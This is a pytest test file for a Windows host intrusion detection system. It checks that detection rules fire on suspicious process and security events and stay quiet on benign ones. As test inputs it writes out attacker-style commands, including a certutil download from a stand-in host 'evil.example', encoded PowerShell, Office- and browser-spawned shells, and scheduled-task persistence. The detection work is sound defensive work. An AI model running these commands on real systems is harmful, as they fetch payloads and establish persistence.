import getpass
from datetime import datetime

from hids.events import Event
from hids.rules import (
    rule_browser_spawned_shell,
    rule_encoded_powershell,
    rule_exec_from_temp,
    rule_lolbin_download,
    rule_office_spawned_shell,
    rule_scheduled_task_created,
)

# Fixed on purpose, not the real time: Event requires a timestamp, but no rule
# reads it, so any value works and a constant keeps runs reproducible. Rules
# that do care about time should build exact times from this (e.g.
# NOW + timedelta(seconds=30)) rather than calling datetime.now().
NOW = datetime(2026, 8, 20, 10, 0, 0)


def _current_user() -> str:
    """Helper: this machine's username, with a fallback for CI runners that have none."""
    try:
        return getpass.getuser()
    except OSError:  # no USERNAME/USER/LOGNAME and no pwd entry
        return "testuser"


# The current user's profile folder; the rules don't depend on the username.
HOME = rf"C:\Users\{_current_user()}"


def make_event(**kwargs) -> Event:
    """Helper: a process-create event with fixed defaults; tests set only the fields they need."""
    defaults = dict(event_id=1, timestamp=NOW, computer="TESTHOST")
    defaults.update(kwargs)
    return Event(**defaults)


def test_encoded_powershell_fires_on_enc_flag():
    """PowerShell run with `-enc` (a base64 payload that hides the real command) fires."""
    event = make_event(image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                        command_line="powershell.exe -enc SQBFAFgA")
    assert rule_encoded_powershell(event) is not None


def test_encoded_powershell_does_not_fire_on_plain_script():
    """Running a normal .ps1 file with -File doesn't fire."""
    event = make_event(image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                        command_line="powershell.exe -File C:\\Scripts\\update.ps1")
    assert rule_encoded_powershell(event) is None


def test_office_spawned_shell_fires():
    """Word launching cmd.exe (the classic malicious-macro pattern) fires."""
    event = make_event(image="C:\\Windows\\System32\\cmd.exe", command_line="cmd.exe /c whoami",
                        parent_image="C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE")
    assert rule_office_spawned_shell(event) is not None


def test_office_spawned_non_shell_child_does_not_fire():
    """Office launching a normal helper (splwow64.exe for printing) doesn't fire."""
    event = make_event(image="C:\\Windows\\System32\\splwow64.exe", command_line="splwow64.exe 12345",
                        parent_image="C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE")
    assert rule_office_spawned_shell(event) is None


def test_browser_spawned_shell_fires():
    """A browser launching a shell (drive-by exploit pattern) fires."""
    event = make_event(image="C:\\Windows\\System32\\cmd.exe", command_line="cmd.exe /c payload.exe",
                        parent_image="C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe")
    assert rule_browser_spawned_shell(event) is not None


def test_browser_spawning_itself_does_not_fire():
    """Chrome starting its own child processes (GPU, renderer) is normal and doesn't fire."""
    event = make_event(image="C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
                        command_line="chrome.exe --type=gpu-process",
                        parent_image="C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe")
    assert rule_browser_spawned_shell(event) is None


def test_scheduled_task_created_fires_on_4698():
    """Windows event 4698 (scheduled task created, a common persistence trick) fires."""
    event = Event(event_id=4698, timestamp=NOW, computer="TESTHOST",
                  extra={"TaskName": "\\Evil\\Persist"})
    assert rule_scheduled_task_created(event) is not None


def test_scheduled_task_deleted_does_not_fire():
    """Event 4699 (task deleted) isn't persistence and doesn't fire."""
    event = Event(event_id=4699, timestamp=NOW, computer="TESTHOST",
                  extra={"TaskName": "\\OldJob"})
    assert rule_scheduled_task_created(event) is None


def test_schtasks_create_via_commandline_fires():
    """`schtasks /create` is caught from the process command line too, for machines
    without event 4698 auditing enabled."""
    event = make_event(image="C:\\Windows\\System32\\schtasks.exe",
                        command_line="schtasks.exe /create /tn Updater /tr C:\\Temp\\upd.exe /sc onlogon")
    assert rule_scheduled_task_created(event) is not None


def test_schtasks_query_does_not_fire():
    """Read-only `schtasks /query` doesn't fire."""
    event = make_event(image="C:\\Windows\\System32\\schtasks.exe", command_line="schtasks.exe /query /tn Updater")
    assert rule_scheduled_task_created(event) is None


def test_lolbin_download_fires_on_certutil_urlcache():
    """certutil misused to download a file (a built-in Windows tool abused by attackers,
    or "LOLBin") fires."""
    event = make_event(image="C:\\Windows\\System32\\certutil.exe",
                        command_line="certutil.exe -urlcache -split -f http://evil.example/x.exe x.exe")
    assert rule_lolbin_download(event) is not None


def test_certutil_verify_does_not_fire():
    """certutil used for its real purpose (checking a certificate) doesn't fire."""
    event = make_event(image="C:\\Windows\\System32\\certutil.exe", command_line="certutil.exe -verify C:\\certs\\a.cer")
    assert rule_lolbin_download(event) is None


def test_exec_from_temp_fires():
    """Running an .exe out of the user's Temp folder (typical for dropped malware) fires."""
    event = make_event(image=rf"{HOME}\AppData\Local\Temp\dropper.exe", command_line="dropper.exe")
    assert rule_exec_from_temp(event) is not None


def test_exec_from_program_files_does_not_fire():
    """Programs installed under Program Files don't fire."""
    event = make_event(image="C:\\Program Files\\Notepad++\\notepad++.exe", command_line="notepad++.exe")
    assert rule_exec_from_temp(event) is None
